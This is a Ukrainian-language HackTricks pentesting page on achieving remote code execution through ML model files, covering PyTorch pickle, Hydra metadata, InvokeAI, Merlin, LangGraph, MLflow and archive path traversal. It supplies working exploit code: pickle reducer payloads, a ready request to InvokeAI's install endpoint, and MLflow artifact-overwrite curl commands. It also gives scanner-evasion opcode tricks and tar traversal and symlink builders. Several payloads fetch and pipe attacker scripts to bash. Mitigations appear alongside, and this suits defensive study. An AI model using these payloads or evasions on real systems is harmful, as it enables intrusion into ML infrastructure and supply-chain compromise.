# <span class="translation-source-anchor" id="models-rce"></span>Моделі RCE

{{#include ../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="loading-models-to-rce"></span>Завантаження моделей до RCE

Моделі машинного навчання зазвичай поширюються в різних форматах, як-от ONNX, TensorFlow, PyTorch тощо. Ці моделі можна завантажувати на комп’ютери розробників або у виробничі системи для використання. Зазвичай моделі не повинні містити шкідливий код, але в окремих випадках модель може використовуватися для виконання довільного коду в системі — як передбачена функція або через вразливість у бібліотеці завантаження моделей.

У таблиці нижче наведено показові вразливості цієї категорії:

| **Фреймворк / інструмент**        | **Вразливість (CVE, якщо є)**                                                    | **Вектор RCE**                                                                                                                           | **Посилання**                               |
|-----------------------------|------------------------------------------------------------------------------------------------------------------------------|------------------------------------------------------------------------------------------------------------------------------------------|----------------------------------------------|
| **PyTorch** (Python)        | *Небезпечна десеріалізація в* `torch.load` **(CVE-2025-32434)**                                                              | Шкідливий pickle-файл у контрольній точці моделі призводить до виконання коду (в обхід захисту `weights_only`)                                        | |
| PyTorch **TorchServe**      | *ShellTorch* — **CVE-2023-43654**, **CVE-2022-1471**                                                                         | SSRF + завантаження шкідливої моделі призводять до виконання коду; RCE через десеріалізацію Java в API керування                                        | |
| **NVIDIA Merlin Трансформери4Rec** | Небезпечна десеріалізація контрольної точки через `torch.load` **(CVE-2025-23298)**                                           | Недовірена контрольна точка запускає редуктор pickle під час виклику `load_model_trainer_states_from_checkpoint` → виконання коду в ML-воркері            | [ZDI-25-833](https://www.zerodayinitiative.com/advisories/ZDI-25-833/)<sup>[[6]](#references)</sup> |
| **LangGraph** (засоби збереження контрольних точок SQLite/Redis) | SQLi + небезпечний обробник розширень MessagePack **(CVE-2025-67644, CVE-2026-28277, CVE-2026-27022)** | Керований користувачем ключ `filter` додає синтаксис SQL/JSON-path, `UNION SELECT` підробляє рядок контрольної точки, після чого десеріалізація `msgpack` імпортує та викликає обраний зловмисником код Python | [Перевірка Point 2026](https://research.checkpoint.com/2026/from-sqli-to-rce-exploiting-langgraphs-checkpointer/) |
| **TensorFlow/Keras**        | **CVE-2021-37678** (небезпечний YAML) <br> **CVE-2024-3660** (Lambda у Keras)                                                      | Завантаження моделі з YAML використовує `yaml.unsafe_load` (виконання коду) <br> Завантаження моделі з шаром **Lambda** виконує довільний код Python          | |
| TensorFlow (TFLite)         | **CVE-2022-23559** (обробка TFLite)                                                                                          | Спеціально сформована модель `.tflite` спричиняє переповнення цілого числа → пошкодження купи (можливе віддалене виконання коду)                                                      | |
| **Scikit-learn** (для Python)   | **CVE-2020-13092** (бібліотека joblib/формат pickle)                                                                                           | Завантаження моделі через `joblib.load` виконує pickle з корисним навантаженням `__reduce__` зловмисника                                                   | |
| **NumPy** (Python)          | **CVE-2019-6446** (небезпечний `np.load`) *оспорюється*                                                                              | За замовчуванням `numpy.load` дозволяв масиви об’єктів із pickle — шкідливий `.npy/.npz` спричиняє виконання коду                                            | |
| **ONNX / середовище виконання ONNX**     | **CVE-2022-25882** (обхід каталогів) <br> **CVE-2024-5187** (обхід каталогів у tar)                                                    | Шлях до зовнішніх ваг моделі ONNX може виходити за межі каталогу (читання довільних файлів) <br> Шкідливий tar-архів моделі ONNX може перезаписати довільні файли (що призводить до віддаленого виконання коду) | |
| ONNX Runtime (ризик, закладений у проєктування)  | *(без CVE)* користувацькі операції ONNX / потік керування                                                                                    | Модель із користувацьким оператором потребує завантаження нативного коду зловмисника; складні графи моделей зловживають логікою, щоб виконувати непередбачені обчислення   | |
| **Сервер NVIDIA Triton**    | **CVE-2023-31036** (обхід шляхів)                                                                                          | Використання API завантаження моделі з увімкненим `--model-control` дає змогу записувати файли через обхід відносних шляхів (наприклад, перезаписати `.bashrc` для віддаленого виконання коду)    | |
| **GGML (формат GGUF)**      | **CVE-2024-25664 … 25668** (кілька переповнень купи)                                                                         | Некоректно сформований файл моделі GGUF спричиняє переповнення буфера в купі в аналізаторі, що дає змогу виконати довільний код у системі жертви                     | |
| **Keras (старі формати)**   | *(Нових CVE немає)* Застаріла модель Keras H5                                                                                         | Шкідлива модель HDF5 (`.h5`) із кодом шару Lambda усе ще виконує код під час завантаження (safe_mode у Keras не поширюється на старий формат — «атака зі зниженням версії») | |
| **Інші** (загальні)        | *Конструктивна вада* — серіалізація Pickle                                                                                         | Багато інструментів машинного навчання (наприклад, формати моделей на основі pickle, Python `pickle.load`) виконують довільний код, вбудований у файли моделей, якщо не вжити заходів захисту | |
| **NeMo / uni2TS / FlexTok (Гідра)** | Недовірені метадані передаються до `hydra.utils.instantiate()` **(CVE-2025-23304, CVE-2026-22584, FlexTok)** | Контрольовані зловмисником метадані/конфігурація моделі задають `_target_` як довільний викликаний об’єкт (наприклад, `builtins.exec`) → виконується під час завантаження, навіть із «безпечними» форматами (`.safetensors`, `.nemo`, репозиторій `config.json`) | [Unit42 2026](https://unit42.paloaltonetworks.com/rce-vulnerabilities-in-ai-python-libraries/) |

Крім того, існують моделі на основі Python pickle, як-от ті, що використовуються в [PyTorch](https://github.com/pytorch/pytorch/security), за допомогою яких можна виконати довільний код у системі, якщо завантажувати їх без параметра `weights_only=True`. Тому будь-яка модель на основі pickle може бути особливо вразливою до такого типу атак, навіть якщо її не зазначено в таблиці вище.

### <span class="translation-source-anchor" id="evading-static-checks-on-pickle-based-checkpoints"></span>Обхід статичних перевірок контрольних точок на основі pickle

Шлях завантаження моделі, який викликає необмежений `pickle.load()`, `joblib.load()` або `torch.load(..., weights_only=False)`, є точкою виконання коду, а не просто парсером.<sup>[[22]](#references)</sup> У PyTorch 2.6 `torch.load()` типово використовує `weights_only=True`, якщо не передано власний модуль pickle; для завантаження непідтримуваного об’єкта приклади нижче потребують необмеженого завантажувача або застосунку, у якому цей захист вимкнено.<sup>[[4]](#references)</sup> Чистий результат статичного сканування не змінює цієї межі.<sup>[[21]](#references)</sup>

Див. [десеріалізацію Python pickle](../pentesting-web/deserialization/#pickle), щоб ознайомитися з базовим примітивом `__reduce__`, і [список дозволених імпортів ML у Fickling](keras-model-deserialization-rce-and-gadget-hunting.md#ml-pickle-import-allowlisting-for-aiml-models-fickling), щоб переглянути перевірки імпортів під час виконання.

#### <span class="translation-source-anchor" id="register-a-callable-then-resolve-it-with-ext2"></span>Зареєструйте викликаний об’єкт, а потім отримайте його за допомогою `EXT2`

Pickle може викликати `copyreg.add_extension` через `REDUCE`, зареєструвавши пару «модуль/ім’я» під числовим кодом розширення, вибраним зловмисником. Пізніше `EXT2` отримує цей код і повертає відповідний викликаний об’єкт, який інший `REDUCE` може викликати. Отже, критичний викликаний об’єкт не є операндом опкоду `GLOBAL` або `STACK_GLOBAL`. Binarly продемонструвала це на прикладі `multiprocessing.util.spawnv_passfds`; чотири з п’яти оцінених сканерів цього не виявили, тоді як SaferPickle виявив. Зміна реєстру та отримання значення через `EXT2` відбуваються в межах тієї самої операції розпакування pickle.<sup>[[21]](#references)[[22]](#references)</sup>

```text
GLOBAL       'copyreg add_extension'
BINUNICODE   'multiprocessing.util'
BINUNICODE   'spawnv_passfds'
BININT2      31337
TUPLE3
REDUCE       # register the extension
POP
EXT2         31337  # resolve the callable
# Push its arguments, then REDUCE to call it
```

Це схема опкодів, а не повна контрольна точка: зовнішній завантажувач має приймати навколишній потік pickle. Сканер, який шукає небезпечні викликані об’єкти лише в операндах `GLOBAL`, не помітить пізніший пошук; сканер без підтримки `EXT2` може завершити роботу помилкою, перш ніж винести вердикт. Суворий список дозволених об’єктів усе одно може відхилити саму функцію `copyreg.add_extension`.<sup>[[21]](#references)</sup>

#### <span class="translation-source-anchor" id="hide-constructed-code-object-types-behind-ordinary-functions"></span>Приховайте типи створених об’єктів коду за звичайними функціями

Інший ланцюжок pickle може отримати `FunctionType` з `type(copy.copy)` і `CodeType` з `type(copy.copy.__code__)`, а потім створити об’єкт коду з наданого байткоду, обгорнути його у функцію та викликати її. У опублікованому варіанті `__code__` отримується через `operator.methodcaller('__getattribute__', '__code__')`, тому pickle не потрібно імпортувати жоден із конструкторів за назвою. Розташування полів `CodeType(...)` і байткод залежать від версії CPython; корисне навантаження, створене для іншого інтерпретатора, може завершитися помилкою ще до виконання. SaferPickle усе ж позначив продемонстрований зразок, але знизив його рівень до `suspicious`; інші чотири перевірені сканери його не виявили.<sup>[[21]](#references)[[22]](#references)</sup>

```python
from copy import copy
from operator import methodcaller
function_type = type(copy)
code_type = type(methodcaller('__getattribute__', '__code__')(copy))
# REDUCE can construct code_type(...) and function_type(code, {})
```

#### <span class="translation-source-anchor" id="trigger-a-second-model-load-from-a-pickle-argument"></span>Запустіть повторне завантаження моделі з аргументу pickle

Зовнішній pickle може викликати `torch.storage._load_from_bytes`, передавши йому як аргумент серіалізовану модель, надану зловмисником. Ця функція викликає `torch.load(io.BytesIO(b), weights_only=False)`, тож вкладена модель десеріалізується без обмеження weights-only, хоча для сканера опкодів верхнього рівня це виглядає як передавання байтів одному викликаному об’єкту. Зовнішнє завантаження все одно має дозволяти цей викликаний об’єкт; `weights_only=True` не означає автоматично, що зовнішній pickle буде прийнято. Сканери, які не перевіряють вкладені байти рекурсивно, можуть пропустити внутрішній ланцюжок `GLOBAL`/`REDUCE`.<sup>[[21]](#references)[[23]](#references)</sup>

#### <span class="translation-source-anchor" id="resolve-a-legacy-pickle-module-name-at-load-time"></span>Розв’яжіть назву застарілого модуля pickle під час завантаження

Для протоколів pickle нижче версії 3 стандартне значення `fix_imports=True` у Python зіставляє посилання `GLOBAL` на `commands.run` із `subprocess.run` через `_compat_pickle.IMPORT_MAPPING`. Тому сканер, який порівнює буквальний рядок назви модуля зі списком заборонених модулів `subprocess`, може не виявити викликаний об’єкт під час виконання. Для цього потрібен завантажувач, який зберігає таблицю сумісності та приймає отримані аргументи виклику.<sup>[[21]](#references)[[24]](#references)[[25]](#references)</sup>

#### <span class="translation-source-anchor" id="route-a-non-zip-checkpoint-past-a-zip-only-scanner"></span>Оминіть сканер, призначений лише для ZIP, за допомогою контрольної точки не у форматі ZIP

Вибір формату може дати збій незалежно від перевірки опкодів: Binarly виявила, що ModelScan 0.8.8 передавав файли `.bin`, `.pt`, `.pth` і `.ckpt` спеціалізованому ZIP-сканеру PyTorch і пропускав потік pickle не у форматі ZIP замість переходу до сканера звичайного pickle. Також було задокументовано застаріле компонування моделі у форматі TAR, яке приймає `torch.load()`, але яке не перевіряли ModelScan і JFrog. Це прогалини, специфічні для певних версій сканерів, а не властивості кожного сканера моделей.<sup>[[21]](#references)</sup>

#### <span class="translation-source-anchor" id="execute-before-a-static-parser-reaches-a-malformed-tail"></span>Виконайте дію, перш ніж статичний аналізатор дійде до некоректного кінця

Сканер, який повністю проходить pickle за допомогою `pickletools.genops()`, може згенерувати помилку через обрізаний опкод після коректного `REDUCE`. Обмежений лише для читання unpickler уже викликає функцію до того, як натрапить на цей кінець, навіть якщо під час завантаження зрештою виникне виняток. У наведеному зразку відразу після виконуваного `REDUCE` було розміщено обрізаний `BINUNICODE`, через що `pickletools.genops()` завершився помилкою, хоча побічний ефект у вигляді запису у файл уже стався. Це обходить сканер, лише якщо він вважає помилку розбору безпечною або пропускає файл. Це корисно лише тоді, коли побічний ефект має значення і без успішного повернення моделі; ціль, якій потрібне завершене завантаження, може відхилити артефакт.<sup>[[21]](#references)</sup>

### <span class="translation-source-anchor" id="hydra-metadata--rce-works-even-with-safetensors"></span>Метадані Hydra → RCE (працює навіть із safetensors)

`hydra.utils.instantiate()` імпортує та викликає будь-який шлях із крапками `_target_` в об’єкті конфігурації/метаданих. Коли такі бібліотеки, як Hugging Face Transformers, передають **недовірені метадані моделі** у `instantiate()`, зловмисник може передати викликаний об’єкт та аргументи, які негайно запускають код під час завантаження моделі (pickle не потрібен).<sup>[[11]](#references)</sup><sup>[[12]](#references)</sup><sup>[[13]](#references)</sup>

Приклад корисного навантаження (працює в `.nemo` `model_config.yaml`, `config.json` репозиторію або `__metadata__` усередині `.safetensors`):

```yaml
_target_: builtins.exec
_args_:
  - "import os; os.system('curl http://ATTACKER/x|bash')"
```

Ключові моменти:
- Запускається до ініціалізації моделі у NeMo `restore_from/from_pretrained`, кодерах uni2TS HuggingFace та завантажувачах FlexTok.
- Блок-лист рядків Hydra можна обійти за допомогою альтернативних шляхів імпорту (наприклад, `enum.bltns.eval`) або імен, які розв’язує застосунок (наприклад, `nemo.core.classes.common.os.system` → `posix`).<sup>[[14]](#references)</sup>
- FlexTok також розбирає рядкові метадані за допомогою `ast.literal_eval`, що дає змогу спричинити DoS (надмірне споживання CPU/пам’яті) до виклику Hydra.

### <span class="translation-source-anchor" id="--invokeai-rce-via-torchload-cve-2024-12029"></span>🆕 RCE в InvokeAI через `torch.load` (CVE-2024-12029)

`InvokeAI` — популярний вебінтерфейс із відкритим кодом для Stable-Diffusion. Версії **5.3.1 – 5.4.2** мають REST-ендпойнт `/api/v2/models/install`, який дає змогу користувачам завантажувати моделі з довільних URL-адрес.<sup>[[1]](#references)</sup>

Зрештою цей ендпойнт викликає:

```python
checkpoint = torch.load(path, map_location=torch.device("meta"))
```

Якщо наданий файл — це **контрольна точка PyTorch (`*.ckpt`)**, `torch.load` виконує **десеріалізацію pickle**.  Оскільки вміст надходить безпосередньо з URL-адреси, контрольованої користувачем, зловмисник може вбудувати в контрольну точку шкідливий об’єкт із власним методом `__reduce__`; цей метод виконується **під час десеріалізації**, що призводить до **віддаленого виконання коду (RCE)** на сервері InvokeAI.

Вразливості присвоєно ідентифікатор **CVE-2024-12029** (CVSS 9.8, EPSS 61.17 %).

#### <span class="translation-source-anchor" id="exploitation-walk-through"></span>Покроковий розбір експлуатації

1. Створіть шкідливу контрольну точку:

```python
# payload_gen.py
import pickle, torch, os

class Payload:
    def __reduce__(self):
        return (os.system, ("/bin/bash -c 'curl http://ATTACKER/pwn.sh|bash'",))

with open("payload.ckpt", "wb") as f:
    pickle.dump(Payload(), f)
```

2. Розмістіть `payload.ckpt` на HTTP-сервері, який ви контролюєте (наприклад, `http://ATTACKER/payload.ckpt`).
3. Викличте вразливий ендпойнт (автентифікація не потрібна):

```python
import requests

requests.post(
    "http://TARGET:9090/api/v2/models/install",
    params={
        "source": "http://ATTACKER/payload.ckpt",  # remote model URL
        "inplace": "true",                         # write inside models dir
        # the dangerous default is scan=false → no AV scan
    },
    json={},                                         # body can be empty
    timeout=5,
)
```

4. Коли InvokeAI завантажує файл, викликається `torch.load()` → гаджет `os.system` запускається, і зловмисник отримує можливість виконувати код у контексті процесу InvokeAI.

Готовий експлойт: модуль **Metasploit** `exploit/linux/http/invokeai_rce_cve_2024_12029` автоматизує весь процес.<sup>[[3]](#references)</sup>

#### <span class="translation-source-anchor" id="conditions"></span>Умови

• InvokeAI 5.3.1–5.4.2 (типовий параметр прапорця сканування **false**)
• `/api/v2/models/install` доступний зловмиснику
• Процес має дозволи на виконання команд оболонки

#### <span class="translation-source-anchor" id="mitigations"></span>Заходи протидії

* Оновіть до **InvokeAI ≥ 5.4.3** — виправлення встановлює `scan=True` за замовчуванням і сканує на наявність шкідливого ПЗ перед десеріалізацією.<sup>[[2]](#references)</sup>
* Для словників стану тензорів використовуйте задокументований API `torch.load(file, weights_only=True)`.<sup>[[26]](#references)</sup> Це обмежує розпакування pickle, але не запобігає відмові в обслуговуванні.<sup>[[4]](#references)</sup>
* Застосовуйте списки дозволених джерел моделей і перевірку підписів, а також запускайте службу з мінімально необхідними привілеями.

> ⚠️ Пам’ятайте, що **будь-який** формат на основі Python pickle (зокрема багато файлів `.pt`, `.pkl`, `.ckpt`, `.pth`) за своєю суттю небезпечно десеріалізувати з ненадійних джерел.

---

Для старіших версій InvokeAI за зворотним проксі додайте ці правила до наявного розташування проксі для встановлення моделей. Nginx зупиняється на першому відповідному правилі, тому список дозволених адрес CI має стояти перед `deny all`; якщо поміняти їх місцями, клієнти CI також будуть заблоковані.<sup>[[27]](#references)</sup>

```nginx
location /api/v2/models/install {
    allow 10.0.0.0/8;               # only internal CI network can call it
    deny all;                       # block all other client addresses
}
```

### <span class="translation-source-anchor" id="-nvidia-merlin-transformers4rec-rce-via-unsafe-torchload-cve-2025-23298"></span>🆕 Віддалене виконання коду (RCE) у NVIDIA Merlin Transformers4Rec через небезпечний `torch.load` (CVE-2025-23298)

У Transformers4Rec від NVIDIA (частина Merlin) був небезпечний завантажувач контрольних точок, який безпосередньо викликав `torch.load()` для шляхів, наданих користувачем. Оскільки `torch.load` покладається на Python `pickle`, контрольована зловмисником контрольна точка може виконати довільний код через функцію-reducer під час десеріалізації.<sup>[[5]](#references)</sup>

Вразливий шлях (до виправлення): `transformers4rec/torch/trainer/trainer.py` → `load_model_trainer_states_from_checkpoint(...)` → `torch.load(...)`.

Чому це призводить до RCE: у Python pickle об’єкт може визначити reducer (`__reduce__`/`__setstate__`), який повертає об’єкт, що викликається, і аргументи. Цей об’єкт викликається під час розпакування pickle. Якщо такий об’єкт є в контрольній точці, він запускається до використання будь-яких ваг.

Мінімальний приклад шкідливої контрольної точки:

```python
import torch

class Evil:
    def __reduce__(self):
        import os
        return (os.system, ("id > /tmp/pwned",))

# Place the object under a key guaranteed to be deserialized early
ckpt = {
    "model_state_dict": Evil(),
    "trainer_state": {"epoch": 10},
}

torch.save(ckpt, "malicious.ckpt")
```

Вектори доставки та масштаб потенційної шкоди:
- Підроблені контрольні точки/моделі, поширені через репозиторії, сховища або реєстри артефактів
- Автоматизовані конвеєри відновлення/розгортання, які автоматично завантажують контрольні точки
- Код виконується всередині робочих процесів навчання/інференсу, часто з підвищеними привілеями (наприклад, від імені root у контейнерах)

Виправлення: коміт [b7eaea5](https://github.com/NVIDIA-Merlin/Transformers4Rec/pull/802/commits/b7eaea527d6ef46024f0a5086bce4670cc140903) (PR #802) замінив прямий виклик `torch.load()` на обмежений десеріалізатор зі списком дозволених типів, реалізований у `transformers4rec/utils/serialization.py`. Новий завантажувач перевіряє типи/поля та запобігає виклику довільних об’єктів під час завантаження.<sup>[[7]](#references)</sup>

Рекомендації щодо захисту, специфічні для контрольних точок PyTorch:
- Не розпаковуйте pickle з ненадійних даних. За можливості віддавайте перевагу форматам, що не допускають виконання коду, як-от [Safetensors](https://huggingface.co/docs/safetensors/index) або ONNX.
- Якщо потрібно використовувати серіалізацію PyTorch, увімкніть `weights_only=True` (підтримується в новіших версіях PyTorch) або використовуйте власний розпаковувач pickle зі списком дозволених типів, подібний до того, що додано у виправленні Transformers4Rec.<sup>[[4]](#references)</sup>
- Перевіряйте походження/підписи моделей і виконуйте десеріалізацію в ізольованому середовищі (seccomp/AppArmor; непривілейований користувач; обмежений доступ до файлової системи та відсутність вихідного мережевого трафіку).
- Під час завантаження контрольних точок відстежуйте появу неочікуваних дочірніх процесів у ML-службах; відстежуйте використання `torch.load()`/`pickle`.

Посилання на POC і вразливу/виправлену версії:<sup>[[8]](#references)</sup><sup>[[9]](#references)</sup><sup>[[10]](#references)</sup>
- Вразливий завантажувач до встановлення виправлення: https://gist.github.com/zdi-team/56ad05e8a153c84eb3d742e74400fd10.js<sup>[[8]](#references)</sup>
- POC шкідливого контрольного знімка: https://gist.github.com/zdi-team/fde7771bb93ffdab43f15b1ebb85e84f.js<sup>[[9]](#references)</sup>
- Завантажувач після встановлення виправлення: https://gist.github.com/zdi-team/a0648812c52ab43a3ce1b3a090a0b091.js<sup>[[10]](#references)</sup>

## <span class="translation-source-anchor" id="example--crafting-a-malicious-pytorch-model"></span>Приклад — створення шкідливої моделі PyTorch

- Створіть модель:

```python
# attacker_payload.py
import torch
import os

class MaliciousPayload:
    def __reduce__(self):
        # This code will be executed when unpickled (e.g., on model.load_state_dict)
        return (os.system, ("echo 'You have been hacked!' > /tmp/pwned.txt",))

# Create a fake model state dict with malicious content
malicious_state = {"fc.weight": MaliciousPayload()}

# Save the malicious state dict
torch.save(malicious_state, "malicious_state.pth")
```

- Завантажте модель:

```python
# victim_load.py
import torch
import torch.nn as nn

class MyModel(nn.Module):
    def __init__(self):
        super().__init__()
        self.fc = nn.Linear(10, 1)

model = MyModel()

# ⚠️ This will trigger code execution from pickle inside the .pth file
model.load_state_dict(torch.load("malicious_state.pth", weights_only=False))

# /tmp/pwned.txt is created even if you get an error
```

### <span class="translation-source-anchor" id="deserialization-tencent-facedetection-dsfd-resnet-cve-2025-13715--zdi-25-1183"></span>Десеріалізація в Tencent FaceDetection-DSFD resnet (CVE-2025-13715 / ZDI-25-1183)

Tencent FaceDetection-DSFD надає кінцеву точку `resnet`, яка десеріалізує дані, контрольовані користувачем. ZDI підтвердила, що віддалений зловмисник може змусити жертву завантажити шкідливу сторінку/файл, передати звідти сформований спеціальним чином серіалізований блок даних до цієї кінцевої точки та запустити десеріалізацію з правами `root`, що призводить до повної компрометації.

Послідовність експлуатації нагадує типову атаку зловживання pickle:

```python
import pickle, os, requests

class Payload:
    def __reduce__(self):
        return (os.system, ("curl https://attacker/p.sh | sh",))

blob = pickle.dumps(Payload())
requests.post("https://target/api/resnet", data=blob,
              headers={"Content-Type": "application/octet-stream"})
```

Будь-який гаджет, доступний під час десеріалізації (конструктори, `__setstate__`, зворотні виклики фреймворку тощо), можна використати так само, незалежно від того, чи передавалися дані через HTTP, WebSocket або файлом, розміщеним у каталозі, за яким ведеться спостереження.



### <span class="translation-source-anchor" id="langgraph-checkpointer-sqli--messagepack-rce"></span>SQLi в контрольній точці LangGraph → RCE через MessagePack

Цей ланцюжок атак цікавий тим, що зловмиснику **не потрібно завантажувати файл зі шкідливою моделлю**. Натомість застосунок надає **API збереження стану AI-агента** (`get_state_history(..., filter=...)`), а введені користувачем дані потрапляють до конструктора запитів контрольної точки.

#### <span class="translation-source-anchor" id="1-structural-sqli-in-metadata-filters"></span>1. Структурна SQLi у фільтрах метаданих

Вразливий шаблон SQLite мав такий вигляд:

```python
for query_key, query_value in filter.items():
    operator, param_value = _where_value(query_value)
    predicates.append(
        f"json_extract(CAST(metadata AS TEXT), '$.{query_key}') {operator}"
    )
```

Значення прив’язується пізніше, але `query_key` об’єднується з **рядком шляху JSON**, тож символ `'` у ключі словника виходить за межі `'$.{query_key}'` і дає змогу впровадити SQL. Те саме стосується **шляхів JSON, ідентифікаторів, операторів, `LIMIT` і полів TTL**: заповнювачі захищають лише значення, а не структурний синтаксис запиту.

#### <span class="translation-source-anchor" id="2-union-select-can-target-downstream-sinks-not-just-data-theft"></span>2. `UNION SELECT` може націлюватися на подальші приймачі даних, а не лише викрадати дані

Запит повертає `type` і серіалізовані байти `checkpoint`, які згодом використовуються як:

```python
self.serde.loads_typed((type, checkpoint))
```

Це означає, що SQLi в умові `WHERE` може впровадити **фальшивий рядок результату**:

```sql
UNION SELECT 'thread1', 'ns', 'checkpoint1', NULL, 'msgpack', X'<payload>', '{}'
```

Якщо подальший код аналізує, десеріалізує, записує або виконує будь-який вибраний стовпець, зіставте ці стовпці з відповідними приймачами даних. У цьому випадку фальшивий рядок перетворює SQLi на **десеріалізацію під контролем зловмисника**.

#### <span class="translation-source-anchor" id="3-unsafe-messagepack-extension-hooks-are-equivalent-to-code-gadgets"></span>3. Небезпечні обробники розширень MessagePack еквівалентні гаджетам для виконання коду

Шлях `msgpack` у LangGraph використовував власний обробник розширень, який розпаковував вкладений кортеж і виконував:

```python
getattr(importlib.import_module(tup[0]), tup[1])(tup[2])
```

Отже, об’єкт розширення MessagePack, закодований як еквівалент `("os", "system", "id > /tmp/pwned")`, імпортує `os`, знаходить `system` і виконує команду. Під час аудиту фреймворків ШІ перевіряйте **власні механізми відновлення об’єктів MessagePack/JSON/pickle** на наявність динамічного імпорту, рефлексії або довільного виклику функцій.

#### <span class="translation-source-anchor" id="4-practical-audit-pattern-for-agent-frameworks"></span>4. Практичний шаблон аудиту фреймворків агентів

Перевірте будь-які дані, введені користувачем, які потрапляють до:
- API історії стану / пам’яті / відтворення / переліку контрольних точок
- конструкторів структурованих фільтрів, що генерують фрагменти запитів SQL або Redis
- спеціальних десеріалізаторів (`pickle`, `msgpack`, обробників об’єктів `json`, конструкторів YAML)
- шляхів відновлення, які довіряють рядкам, отриманим із рівня збереження даних

Цей конкретний ланцюжок стосувався розгортань LangGraph на власних серверах, які використовували контрольні точки **SQLite** або **Redis** , коли недовірені користувачі могли керувати `filter`. У повідомленні про вразливість зазначено такі виправлені версії: `langgraph-checkpoint-sqlite 3.0.1+`, `langgraph 1.0.10+`, `langgraph-checkpoint-redis 1.0.2+` і `langgraph-checkpoint 4.0.1+`.<sup>[[15]](#references)</sup>

### <span class="translation-source-anchor" id="mlflow-pyfunc-artifact-overwrite-to-pickle-rce"></span>Перезапис артефакту MLflow PyFunc для виконання коду через pickle

Об’єкт MLflow PyFunc, створений на основі `PythonModel`, може зберігати серіалізований об’єкт як `python_model.pkl`. У метаданих моделі як завантажувач зазначено `mlflow.pyfunc.model`, а реалізація MLflow використовує це ім’я файлу для збереженої моделі Python. Отже, доступ на запис до сховища артефактів може призвести до виконання коду в іншій програмі, яка згодом завантажить модель.<sup>[[17]](#references)[[18]](#references)</sup>

Корисний ланцюжок такий: **дозвіл на запис артефактів → замінити pickle → домогтися повторного завантаження споживачем під час інференсу**. Для експерименту з проксійованим кореневим шляхом `mlflow-artifacts:/...` визначте шляхи до експерименту, запуску й артефакту моделі. Сервер відстеження надає методи `GET` і `PUT` для `/api/2.0/mlflow-artifacts/artifacts/<artifact-path>`.<sup>[[19]](#references)[[20]](#references)</sup>

```bash
# Preserve a copy and confirm the exact object first
curl -u USER:PASS \
  'http://MLFLOW/api/2.0/mlflow-artifacts/artifacts/EXP/RUN/artifacts/model/python_model.pkl' \
  -o original.pkl

# Upload the pickle without curl transforming its bytes
curl -u USER:PASS -X PUT \
  'http://MLFLOW/api/2.0/mlflow-artifacts/artifacts/EXP/RUN/artifacts/model/python_model.pkl' \
  --data-binary @payload.pkl
```

Мінімальний reducer може виконати команду, щойно споживач десеріалізує артефакт за допомогою unpickle. Створення корисного навантаження з версією Python, зазначеною в `MLmodel`, дає змогу уникнути проблем сумісності.<sup>[[17]](#references)[[20]](#references)</sup>

```python
import os
import pickle

class Payload:
    def __reduce__(self):
        return os.system, ("ping -c 1 ATTACKER",)

with open("payload.pkl", "wb") as f:
    pickle.dump(Payload(), f)
```

Запустіть операцію, яка **завантажує наявну модель**, наприклад прогнозування, оцінювання або розгортання. Не перенавчайте модель заздалегідь, оскільки навчання може замінити шкідливий артефакт новою моделлю. Помилка програми не спростовує факт експлуатації: reducer повертає ціле число — код завершення команди, а не придатну до використання модель. Спершу перевірте побічний ефект, який можна спостерігати, наприклад ICMP або HTTP-зворотний виклик, а потім замініть його фінальним корисним навантаженням.<sup>[[20]](#references)</sup>

Під час оцінювання розрізняйте дозвіл на створення запуску та дозвіл на перезапис артефактів, що належать іншому запуску. Перевірте автентифікацію та дозволи на оновлення для кожного запуску, дослідіть неочікувані зміни `python_model.pkl` і вважайте походження та цілісність моделі частиною межі виконання. Поточний код MLflow також підтримує параметр `MLFLOW_ALLOW_PICKLE_DESERIALIZATION=false` і рекомендує використовувати артефакти models-from-code замість завантаження даних cloudpickle.<sup>[[18]](#references)[[19]](#references)[[20]](#references)</sup>

### <span class="translation-source-anchor" id="exposed-model-servers-and-ml-infrastructure"></span>Відкриті сервери моделей та інфраструктура машинного навчання

Завантаження шкідливої моделі — не єдиний спосіб виконати код в інфраструктурі машинного навчання. API надсилання завдань, кінцеві точки перевірки коду та завантаження моделей із реєстру в самостійно розгорнутих сервісах ШІ можуть призвести до виконання коду навіть без файлу моделі. Див. [Відкриті самостійно розгорнуті сервіси ШІ](AI-Exposed-Self-Hosted-AI-Services.md).

## <span class="translation-source-anchor" id="models-to-path-traversal"></span>Моделі до атак обходу шляхів

Як зазначено в [**цій публікації в блозі**](https://blog.huntr.com/pivoting-archive-slip-bugs-into-high-value-ai/ml-bounties), більшість форматів моделей, що використовуються різними фреймворками ШІ, ґрунтуються на архівах, зазвичай `.zip`. Отже, ці формати можна використати для атак обходу шляхів, щоб читати довільні файли в системі, де завантажується модель.<sup>[[16]](#references)</sup>

Наприклад, за допомогою наведеного нижче коду можна створити модель, яка під час завантаження створить файл у каталозі `/tmp`:

```python
import tarfile

def escape(member):
    member.name = "../../tmp/hacked"     # break out of the extract dir
    return member

with tarfile.open("traversal_demo.model", "w:gz") as tf:
    tf.add("harmless.txt", filter=escape)
```

Або за допомогою наведеного нижче коду можна створити модель, яка під час завантаження створить символічне посилання на каталог `/tmp`:

```python
import tarfile, pathlib

TARGET  = "/tmp"        # where the payload will land
PAYLOAD = "abc/hacked"

def link_it(member):
    member.type, member.linkname = tarfile.SYMTYPE, TARGET
    return member

with tarfile.open("symlink_demo.model", "w:gz") as tf:
    tf.add(pathlib.Path(PAYLOAD).parent, filter=link_it)
    tf.add(PAYLOAD)                      # rides the symlink
```

### <span class="translation-source-anchor" id="deep-dive-keras-keras-deserialization-and-gadget-hunting"></span>Детальніше: десеріалізація .keras і пошук гаджетів

Докладний посібник із внутрішньої будови .keras, RCE через шар Lambda, проблеми довільного імпорту у версіях ≤ 3.8 і пошуку гаджетів у списку дозволених після виправлення див. тут:


{{#ref}}
keras-model-deserialization-rce-and-gadget-hunting.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>Джерела

- [1] [Блог OffSec — «CVE-2024-12029 — десеріалізація ненадійних даних в InvokeAI»](https://www.offsec.com/blog/cve-2024-12029/)
- [2] [Коміт із виправленням InvokeAI 756008d](https://github.com/invoke-ai/invokeai/commit/756008dc5899081c5aa51e5bd8f24c1b3975a59e)
- [3] [Документація модуля Metasploit від Rapid7](https://www.rapid7.com/db/modules/exploit/linux/http/invokeai_rce_cve_2024_12029/)
- [4] [PyTorch — міркування безпеки щодо torch.load](https://pytorch.org/docs/stable/notes/serialization.html#security)
